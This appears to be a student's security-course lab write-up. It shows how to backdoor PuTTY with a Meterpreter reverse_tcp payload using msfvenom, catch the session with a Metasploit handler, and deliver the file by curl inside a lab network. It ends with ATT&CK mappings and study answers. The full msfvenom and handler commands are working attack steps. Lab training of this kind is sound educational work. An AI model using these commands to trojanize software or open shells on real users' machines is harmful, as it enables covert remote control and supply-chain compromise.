## [😱Main DOC 😱](https://github.com/sophialevasseur/SEC-335/wiki/Week-5-%E2%80%90-Initial-Access-and-Execution)

<img width="471" height="107" alt="image" src="https://github.com/user-attachments/assets/ddbddccd-a363-4596-81e3-4e84122a0e3f" />

# 🌲Steps🌲

## 🌹Windows🌹  
### ⚡1. Download several legitimate Windows executables you would use regularly (e.g., PuTTY, WinSCP, or apps from PortableApps.com)⚡

<img width="281" height="365" alt="image" src="https://github.com/user-attachments/assets/b0fd15ca-73ed-4dea-8d41-4037828ec8f6" />

## 🌹On Kali🌹
### ⚡1.5 prep kali for transfer⚡
   * `cd ~/Desktop`
   * `pip3 install uploadserver --break-system-packages`
   * `python3 -m uploadserver 8000`

**My screenshot is incorrect, it is showing http.server rather than uploadserver**

<img width="442" height="172" alt="image" src="https://github.com/user-attachments/assets/7250fd9a-03fb-436c-a3eb-6515f0a93579" />

***
## 🌹Windows VM🌹
### ⚡1.75 Transfer to C2 machine⚡
   * `curl.exe -X POST http://10.0.17.49:8000/upload -F "files=@C:\Users\champuser\Desktop\putty.exe"`
<img width="674" height="107" alt="image" src="https://github.com/user-attachments/assets/de5eaa9a-cd16-4106-9336-42f2becfef04" />

***
<img width="690" height="119" alt="image" src="https://github.com/user-attachments/assets/0477bc60-7dc3-44a3-846f-024dc3947945" />

***
<img width="694" height="237" alt="image" src="https://github.com/user-attachments/assets/18854c43-8a28-4bc0-88ee-a2e0e97ed11f" />


### ⚡ 2. Locate a resource on backdooring EXE files with msfvenom to understand the technique⚡
   * [Backdooring EXE Files](https://www.offsec.com/metasploit-unleashed/backdooring-exe-files/)

### ⚡3. Use msfvenom to embed a Meterpreter payload into the executable⚡
* Use msfvenom to inject a meterpreter reverse payload into our executable, encode it three times using shikata_ga_nai and save the backdoored file into our webroot directory.
   * `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.17.49 LPORT=7777 -f exe -x ~/Desktop/putty.exe -k -o ~/Desktop/putty_bd.exe`

<img width="593" height="210" alt="image" src="https://github.com/user-attachments/assets/ce30a564-d2d7-4bed-8269-5ec210e87258" />

### ⚡4. Set up your Metasploit listener to receive the connection⚡
* Since we have selected a reverse meterpreter payload, we need to setup the exploit handler to handle the connection back to our attacking machine.
   * msf > `use exploit/multi/handler`
   * msf exploit(handler) > `set PAYLOAD windows/x64/meterpreter/reverse_tcp`
   * msf exploit(handler) > `set LHOST 10.0.17.49`
   * msf exploit(handler) > `set LPORT 7777`
   * msf exploit(handler) > `exploit -j`
<img width="431" height="212" alt="image" src="https://github.com/user-attachments/assets/242c29ad-cc26-4430-b3ba-6f058faa9fe9" />


## 🌹Windows🌹  
### ⚡5. Execute the backdoored program on your Windows 10 VM⚡
* Curl it to your Windows machine:
   * `curl.exe http://10.0.17.49:8000/putty_bd.exe -o putty_bd.exe`
* Execute the backdoored putty:
   * `.\putty_bd.exe`
<img width="590" height="123" alt="image" src="https://github.com/user-attachments/assets/eae74eb8-9ae1-4f6c-be84-33a75359bb79" />


***
<img width="416" height="78" alt="image" src="https://github.com/user-attachments/assets/375b242c-afce-4c04-98d0-40a738a4672d" />


### ⚡6. Verify that a Meterpreter session is established⚡
* On your kali VM type sessions in the meterpreter session so you can verify the session is active and working.

<img width="656" height="185" alt="image" src="https://github.com/user-attachments/assets/de0a4905-005e-4059-af70-5eadefaf57a5" />


***


<img width="474" height="91" alt="image" src="https://github.com/user-attachments/assets/e27aab2a-c043-4b1e-92e5-1031036ce308" />

# 💯Submission 💯
<img width="476" height="222" alt="image" src="https://github.com/user-attachments/assets/a46bfa20-3f98-4f7c-9fe0-c44139df3a50" />

* Submit a video showing:
   * the Metasploit commands used to embed the payload, 
   * the Meterpreter session being established when executing the backdoored program, 
   * the original program still functions correctly (for example, if you backdoor putty, then show that it can still connect to an SSH server). 
   * an explanation of how this technique achieves persistence and evasion, and 
   * the MITRE ATT&CK technique ID. 

* MITRE ATT&CK technique ID:

| Step | Technique | MITRE ATT&CK ID | 
| -- | -- | -- | 
| Trojanized legitimate software | Compromise Software Supply Chain | T1195.002 |
| Binary padding/injection | Obfuscated Files: Binary Padding | T1027.001 |
| Backdoor via legitimate software | Compromise Host Software Binary | T1554 |
| Reverse shell callback | Non-Standard Port | T1571 |


### ❓Questions to Answer❓
1. Why is it difficult for antivirus software to detect backdoored executables? 
   * It is difficult for antivirus software to detect backdoored executables because they blend very seamlessly into the real programs used. In this task, we see how easy it was for us to create a fake putty file that executes our malicious code on the target computer. 
2. How could an attacker distribute a backdoored executable at scale?
   * An attacker could distribute a backdoored executable at scale by using a technique called Search Engine Optimization (SEO) poisoning. This attack is occurs when a hacker manipulates search engine results so that malicious websites are pushed to the top of the page. 
3. What is the risk of using unsigned or unverified software from third-party sources?
   * The risk of using unsigned or unverified software from third party sources is that your device could be exposed to malicious executables, malware, viruses, and a lot of nasty things that could harm your device.
